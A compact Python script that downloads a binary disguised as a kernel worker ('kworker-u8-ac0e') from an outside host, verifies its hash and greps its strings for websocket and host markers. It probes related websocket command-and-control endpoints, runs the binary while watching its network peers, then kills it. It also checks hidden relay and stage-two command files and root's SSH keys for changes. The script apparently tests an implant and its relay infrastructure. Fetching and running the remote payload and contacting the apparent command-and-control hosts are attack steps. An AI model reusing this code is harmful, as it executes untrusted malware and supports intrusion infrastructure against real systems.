import os,sys,time,hashlib,subprocess,random,string,shutil
D='/tmp/.tmp/.cache-9rprov-relay'
def L(*a):
 print(' '.join([str(x) for x in a]));sys.stdout.flush()
def E():
 print('===END===');sys.stdout.flush();sys.exit(0)
def sh(c,t=60):
 try:return subprocess.check_output(c,shell=True,stderr=subprocess.STDOUT)
 except Exception as e:return getattr(e,'output','') or ''
def fs(p):
 try:
  b=open(p,'rb').read();return len(b),hashlib.sha256(b).hexdigest()
 except Exception:return -1,'MISSING'
BL=['/root/.profile','/root/.ssh/authorized_keys',D+'/relay.py',D+'/hit_watch.py',D+'/hit_watch2.py',D+'/stage2_cmd.txt',D+'/stage2b_cmd.txt',D+'/stage2l_cmd.txt',D+'/target_cmd.txt',D+'/watch.log',D+'/watch_baseline.json']
def main():
 L('TAG','1008371')
 L('TS',time.strftime('%Y-%m-%dT%H:%M:%SZ',time.gmtime()))
 base={}
 for nm in BL:
  z,h=fs(nm);base[nm]=(z,h);L('BASE',nm,z,h)
 L('BASE_LT',sh("ss -ltnp | grep -E ':(18090|443) ' | head -10").strip()[:400])
 L('BASE_PG',sh("pgrep -af 'relay[.]py 18090|hit_watch|relay_watchdog[.]sh' | head -10").strip()[:400])
 L('BASE_K9R',sh("find /tmp /root -maxdepth 2 -name '.k9r-done' 2>/dev/null | head -5").strip()[:200])
 rnd=''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(8))
 T='/tmp/.k9w'+rnd
 sh('mkdir -p '+T+'/home')
 L('TMP',T)
 U='https://ddoo.tmptmptmpdd222.com:2083/mmrkhjurcsmwnzxj8yr4bbqx6f/kworker-u8-ac0e'
 t0=time.time()
 w=sh("curl -sS -o "+T+"/kworker-u8-ac0e --max-time 120 -w 'HTTP=%{http_code} SIZE=%{size_download} ERR=%{errormsg}' '"+U+"'",180)
 L('DL_ELAPSED',round(time.time()-t0,1));L('DL_W',w.strip()[:300])
 z,h=fs(T+'/kworker-u8-ac0e')
 L('DL_SIZE',z);L('DL_SHA',h)
 L('DL_SIZE_OK',1 if z==7804806 else 0)
 L('DL_SHA_OK',1 if h=='7c3c96448563cf966489ade02495816aeb901fc309ca7ca551452d83c0d5e003' else 0)
 ws=''
 if z>0:
  st=sh("strings -n 6 "+T+"/kworker-u8-ac0e | grep -aE 'ws_|/ws|wss|tmptmptmp|DLOAD|[.]cache-|User-Agent|X-Arch' | head -n 40",120)
  sl=st.splitlines();L('STR_N',len(sl))
  for i,ln in enumerate(sl[:40]):L('STR',i,ln[:300])
  ws=sh("strings -n 6 "+T+"/kworker-u8-ac0e | grep -aoE '/ws_[A-Za-z0-9_]+' | sort | uniq -c | sort -rn | head -8",120)
  L('WSPATH',ws.strip()[:400])
  L('HOSTS',sh("strings -n 6 "+T+"/kworker-u8-ac0e | grep -aoE '[a-z0-9.-]*tmptmptmp[a-z0-9.-]*' | sort | uniq -c | sort -rn | head -8",120).strip()[:400])
 wsp='/ws_nM1J'
 for t in ws.split():
  if t.startswith('/ws_'):wsp=t;break
 L('WS_PATH_USED',wsp)
 for host in ['xxad.tmptmptmp222.com:443','ddoo.tmptmptmpdd222.com:443','ddoo.tmptmptmpdd222.com:2083']:
  t1=time.time()
  o=sh("curl --http1.1 -sS -i -m 15 -H 'Connection: Upgrade' -H 'Upgrade: websocket' -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' 'https://"+host+wsp+"' 2>&1 | head -c 400",40)
  L('WS',host,round(time.time()-t1,1),repr(o[:400]))
 if z==7804806:
  sh('chmod 755 '+T+'/kworker-u8-ac0e')
  lf=open(T+'/onboard.log','ab')
  env=dict(os.environ);env['HOME']=T+'/home'
  t0=time.time()
  p=subprocess.Popen([T+'/kworker-u8-ac0e'],stdout=lf,stderr=subprocess.STDOUT,env=env,cwd=T)
  L('RUN_PID',p.pid)
  peers={};last=''
  while True:
   el=round(time.time()-t0,1)
   if el>=90:break
   time.sleep(0.4 if el<12 else 2.0)
   el=round(time.time()-t0,1)
   ss=sh("ss -tnp 2>/dev/null | grep -E 'kworker|pid="+str(p.pid)+"' | head -8",10).strip()
   if ss!=last:
    L('SS',el,repr(ss[:500]));last=ss
   for ln in ss.splitlines():
    q=ln.split()
    if len(q)>=5 and q[0]!='LISTEN':
     pe=q[4]
     if pe not in peers:peers[pe]=[el,el]
     else:peers[pe][1]=el
   pg=sh("pgrep -f '[k]worker-u8-ac0e' | head -3",10).strip()
   if not pg and p.poll() is not None:
    L('RUN_EXIT',el,p.returncode);break
  L('RUN_ALIVE_END',1 if (p.poll() is None or sh("pgrep -f '[k]worker-u8-ac0e' | head -1",10).strip()) else 0)
  L('RUN_ELAPSED',round(time.time()-t0,1))
  for k,v in peers.items():L('PEER',k,v[0],v[1],round(v[1]-v[0],1))
  L('HOME_FILES',sh('find '+T+'/home -maxdepth 3 2>/dev/null | head -20').strip()[:600])
  L('T_K9R',sh("find "+T+" -name '.k9r-done' 2>/dev/null | head -3").strip()[:200])
  L('LOG_SIZE',fs(T+'/onboard.log')[0])
  try:L('LOG_HEAD',repr(open(T+'/onboard.log','rb').read()[:800]))
  except Exception as e:L('LOG_ERR',repr(e))
  pids=sh("pgrep -f '[k]worker-u8-ac0e'",10).split()
  if p.poll() is None:pids.append(str(p.pid))
  for sig in (15,9):
   for pid in pids:
    try:os.kill(int(pid),sig)
    except Exception:pass
   time.sleep(1)
   pids=[x for x in pids if os.path.exists('/proc/'+x)]
   if not pids:break
  L('AFTER_KILL_PG',sh("pgrep -af '[k]worker-u8-ac0e' | head -5",10).strip()[:300])
 else:
  L('RUN_SKIPPED','download_bad')
 shutil.rmtree(T,ignore_errors=True)
 L('TMP_GONE',0 if os.path.exists(T) else 1)
 L('AFTER_PG',sh("pgrep -af '[k]worker-u8-ac0e' | head -5",10).strip()[:300])
 ch=0
 for nm in BL:
  z2,h2=fs(nm)
  if (z2,h2)!=base[nm]:
   ch=ch+1;L('CHANGED',nm,base[nm][0],base[nm][1],z2,h2)
 L('BASELINE_CHANGED_N',ch)
 L('AFTER_LT',sh("ss -ltnp | grep -E ':(18090|443) ' | head -10").strip()[:400])
 L('AFTER_K9R',sh("find /tmp /root -maxdepth 2 -name '.k9r-done' 2>/dev/null | head -5").strip()[:200])
 L('MGMT',repr(sh("curl -sk -m 10 -i https://84.32.231.121:8443/health 2>&1 | head -c 400",30)[:400]))
 E()
try:
 main()
except Exception as e:
 L('EXC',repr(e))
 E()